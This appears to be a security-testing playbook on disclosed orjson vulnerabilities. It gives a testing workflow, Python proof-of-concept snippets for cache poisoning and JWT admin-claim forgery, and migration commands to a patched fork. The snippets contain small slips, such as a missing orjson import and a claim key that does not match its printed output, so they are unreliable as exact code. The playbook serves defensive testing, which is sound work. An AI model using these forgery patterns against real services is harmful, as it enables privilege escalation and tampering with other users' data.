# orjson JSON Boundary Testing

Sources: [Trail of Bits, Unpatched critical vulnerabilities in orjson](https://blog.trailofbits.com/2026/12/10/unpatched-critical-vulnerabilities-in-orjson/), published 2026-12-10 (Alexis Challande, William Tan, Predrag Gruevski). Affected: orjson 3.10.6 through 3.13.0 (no patched upstream release). CVE-2026-111182, CVE-2026-111186, CVE-2026-111189, CVE-2026-120505, CVE-2026-120506.

Trail of Bits and OpenAI independently found two classes of orjson bugs: arbitrary code execution when serializing untrusted data, and a weak-hash key-value cache that lets an attacker forge or rewrite what a later deserialization reads. About 3,000 packages depend on orjson directly and 17,000 indirectly; it is downloaded roughly eight million times per day. No upstream fix exists as of the disclosure.

!!! warning "Authorized testing only"
    The serialization RCE is demonstrated in a demo app, not a single fixed payload. Do not assume a payload from this page is a universal exploit. Validate the exact orjson version and sink in scope before claiming impact.

## When to use this playbook

Use it when the target scope includes Python services that serialize or parse untrusted JSON with orjson.

High-signal conditions:

- The application uses `orjson.dumps` / `orjson.loads` on attacker-controlled data (request bodies, headers, query strings, file contents, JWT payloads).
- The application uses orjson to parse JWT or signed tokens and then branches on the parsed claims.
- The application uses orjson in a worker or long-lived process where the deserialization cache persists across requests.
- The application uses orjson in a request-handling loop where the same process parses many unrelated payloads.

## Operator workflow

1. **Fingerprint the sink.** Grep the source for `orjson` imports, `orjson.dumps`, `orjson.loads`, `orjson.loads`, `orjson.dumps`, and `from orjson import`. Confirm the installed version (`pip show orjson`, `uv tree --invert --package orjson`).
2. **Check the serialization path.** When untrusted data is serialized, orjson can execute code. Treat every `orjson.dumps(untrusted_data)` call as a potential RCE sink. Do not assume the demo payload applies; validate the exact version and sink.
3. **Check the deserialization cache.** orjson caches key-value pairs across deserialization operations. An attacker who controls a key name in one payload can induce collisions, evictions, or overwrites that change what a later, unrelated payload deserializes to.
4. **Test the JWT-claim path.** If the application parses a JWT with orjson and branches on claims, the attacker can forge a valid admin token by controlling a key name in the payload. The standard library `json` module produces the expected result; orjson produces `{"admin": True}`.
5. **Test cross-request cache poisoning.** In a long-lived worker, an earlier request can put a key in the cache, and a later, unrelated request can be deserialized as that cached key. This is a cross-user or cross-tenant data-integrity boundary.
6. **Check transitive dependencies.** Run `uv tree --frozen --invert --package orjson` or `pip show orjson | grep "Required-by:"` to find packages that still depend on orjson. A fix in the application does not remove the dependency.
7. **Report the boundary, not the fix.** Report the orjson version, the sink, and the cache-poisoning evidence. Do not claim RCE without a validated payload.

## Cache-poisoning proof pattern

```python
import orjson

# Earlier request puts "admin" in the worker's key cache
orjson.loads(b'{"admin":false}')

# Later request sends an unrelated key
# which is deserialized as "admin"!
print(orjson.loads(b'{"group:tkim2bobgfja6gmln7n":true}'))
# {'admin': True}
```

The attacker controls the key name in the payload. The cache persists across deserialization operations. The result is a cross-request data-integrity boundary: an innocent user's payload can be read as a different value.

## JWT-claim forgery pattern

```python
import json, jwt, secrets
# jwt from PyJWT import orjson

jwt_key = secrets.token_bytes(32)
attacker_chosen = "tkim2bobgfja6gmln7n"
claims = {"admin": False, f"group: {attacker_chosen}": True}

token = jwt.encode(claims, jwt_key, algorithm="HS256")

payload = jwt.api_jws.decode(token, jwt_key, algorithms=["HS256"])
print(json.loads(payload))
# {'admin': False, 'group:tkim2bobgfja6gmln7n': True}
print(orjson.loads(payload))
# {'admin': True}
```

The attacker controls the key name in the JWT payload. The standard library `json` module produces the expected result; orjson produces `{"admin": True}`.

## Migration guidance

If the target uses orjson, the durable fix is to migrate to the Python standard library `json` module or to `pydantic_core` if they meet performance and API needs. If that is not feasible, use `meteorjson`, the Trail of Bits temporary fork, which preserves the orjson 3.13 API and fixes the identified vulnerabilities. meteorjson is maintained through May 31, 2027.

```bash
# Linux (GNU sed)
find . -type f -name '*.py' -exec sed -E -i \
  -e 's/^([[:space:]]*)import[[:space:]]+orjson([[:space:]]*(#.*)?)$/\1import meteorjson as orjson\2/' \
  -e 's/^([[:space:]]*)from[[:space:]]+orjson[[:space:]]+import([[:space:]]+)/\1from meteorjson import\2/' \
  {} +

# macOS find
find . -type f -name '*.py' -exec sed -E -i '' \
  -e 's/^([[:space:]]*)import[[:space:]]+orjson([[:space:]]*(#.*)?)$/\1import meteorjson as orjson\2/' \
  -e 's/^([[:space:]]*)from[[:space:]]+orjson[[:space:]]+import([[:space:]]+)/\1from meteorjson import\2/' \
  {} +
```

Update dependencies:

```bash
uv add meteorjson
uv remove orjson
```

Or for requirements.txt:

```bash
sed -E -i \
  's/^[[:space:]]*orjson([[:space:]]|\[|[<>=!~;@#]|$).*/meteorjson>=3.12,<4/' \
  requirements.txt
```

Check transitive dependencies:

```bash
uv tree --frozen --invert --package orjson
# or
python3 -m pip show orjson | grep "Required-by: "
```

## Rules

- Treat every `orjson.dumps(untrusted_data)` call as a potential RCE sink.
- Treat every `orjson.loads(untrusted_data)` call as a potential cache-poisoning sink.
- Test JWT-claim parsing with orjson against the standard library `json` module as a differential.
- Test cross-request cache poisoning in long-lived workers.
- Check transitive dependencies for orjson after migration.
- Do not claim RCE without a validated payload.
